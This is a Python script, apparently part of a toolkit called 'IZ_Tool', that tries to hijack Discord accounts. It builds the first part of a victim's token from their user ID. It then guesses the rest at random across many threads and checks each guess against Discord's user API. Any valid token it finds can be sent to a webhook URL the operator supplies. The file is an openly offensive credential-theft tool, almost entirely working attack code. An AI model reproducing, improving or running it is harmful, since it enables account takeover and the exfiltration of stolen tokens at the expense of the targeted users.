import os
import base64
import random
import string
import requests
import json
import threading
from rgbprint import gradient_print

menu = r"""
            ____             __       ______                   
           / __ )_______  __/ /____  / ____/___  _____________ 
          / __  / ___/ / / / __/ _ \/ /_  / __ \/ ___/ ___/ _ \
         / /_/ / /  / /_/ / /_/  __/ __/ / /_/ / /  / /__/  __/
        /_____/_/   \__,_/\__/\___/_/    \____/_/   \___/\___/ 
                                                       
"""
menu2 = """
[0] Back to main
[1] Brute Force Token
"""

def show_menu():
    gradient_print(menu, menu2, start_color=(0,0,0), end_color=(255,255,255))

def brute_force():
    try:
        
        gradient_print(" Victime ID >> ", start_color=(128,128,128), end_color=(255,255,255))
        userid = input()
        OnePartToken = str(base64.b64encode(userid.encode("utf-8")), "utf-8")
        motifs = ["=", "==", "==="]
        for motif in motifs:
            if OnePartToken.endswith(motif):
                OnePartToken = OnePartToken[:-len(motif)]
        gradient_print(f"Part One Token: {OnePartToken}",start_color=(128,128,128), end_color=(255,255,255)) 

        gradient_print(" Find the second part by brute force? (y/n) >> ", start_color=(128,128,128), end_color=(255,255,255))
        brute = input().strip().lower()
        if brute not in ['y', 'yes']:
            return


        gradient_print(" Webhook? (y/n) >> ", start_color=(128,128,128), end_color=(255,255,255))
        webhook = input().strip().lower()

        if webhook in ['y', 'yes']:
            gradient_print(" Webhook URL >> ", start_color=(128,128,128), end_color=(255,255,255))
            webhook_url = input().strip()

            gradient_print(f" Checking Webhook: {webhook_url} ", start_color=(128,128,128), end_color=(255,255,255))

        try:
            gradient_print(" Threads Number >> ", start_color=(128,128,128), end_color=(255,255,255))
            threads_number = int(input())
        except:
            gradient_print("[-] Invalid number", start_color=(255,102,102), end_color=(139,0,0))
            return


        def send_webhook(embed_content):
            payload = {
                'embeds': [embed_content],
                'username': 'WebhookUsername',
                'avatar_url': 'WebhookAvatarURL'
            }
            headers = {'Content-Type': 'application/json'}
            requests.post(webhook_url, data=json.dumps(payload), headers=headers)

        def token_check():
            first = OnePartToken
            second = ''.join(random.choice(string.ascii_letters + string.digits + '-' + '_') for _ in range(random.choice([6])))
            third = ''.join(random.choice(string.ascii_letters + string.digits + '-' + '_') for _ in range(random.choice([38])))
            token = f"{first}.{second}.{third}"

            try:
                response = requests.get('https://discord.com/api/v8/users/@me', headers={'Authorization': token, 'Content-Type': 'application/json'})
                if response.status_code == 200:
                    if webhook.lower() == 'y':
                        embed_content = {
                            'title': f'Token Valid !',
                            'description': f"**Token:**\n```{token}```",
                            'color': 0x00FF00,
                            'footer': {"text": 'WebhookUsername', "icon_url": 'WebhookAvatarURL'}
                        }
                        send_webhook(embed_content)
                        gradient_print(f"Status: Valid Token: {token}", start_color=(0,100,0), end_color=(144,238,144))
                    else:
                        gradient_print(f"Status: Valid Token: {token}", start_color=(0,100,0), end_color=(144,238,144))
                else:
                    gradient_print(f"Status: Invalid Token: {token}", start_color=(139,0,0), end_color=(255,102,102))
            except:
                gradient_print(f"Status: Error Token: {token}", start_color=(139,0,0), end_color=(255,102,102))

        def request():
            threads = []
            try:
                for _ in range(threads_number):
                    t = threading.Thread(target=token_check)
                    t.start()
                    threads.append(t)
            except:
                gradient_print(f"Invalid number", start_color=(139,0,0), end_color=(255,102,102))
                return

            for thread in threads:
                thread.join()

        while True:
            request()
    except Exception as e:
        gradient_print(f"[Error] {e}\033[0m", start_color=(139,0,0), end_color=(255,102,102))

def main():
    while True:
        os.system('cls' if os.name == 'nt' else 'clear')
        show_menu()
        try:
            gradient_print("┌───( User@IZTool )─/Main ]", start_color=(128, 128, 128), end_color=(255, 255, 255),)
            choice = int(input("└─ $"))
            if choice == 0:
                os.system('python IZ_Tool.py')
                break
            elif choice == 1:
                os.system('cls' if os.name == 'nt' else 'clear')
                gradient_print(menu, start_color=(128,128,128), end_color=(255,255,255))
                brute_force()
            else:
                print("\033[31m[!]\033[0m Invalid choice \033[31m[!]\033[0m")
        except ValueError:
            print("\033[31mPlease enter a valid number\033[0m")
        input("\n\033[31mPress Enter to return to the menu...\033[0m")

if __name__ == "__main__":
    main()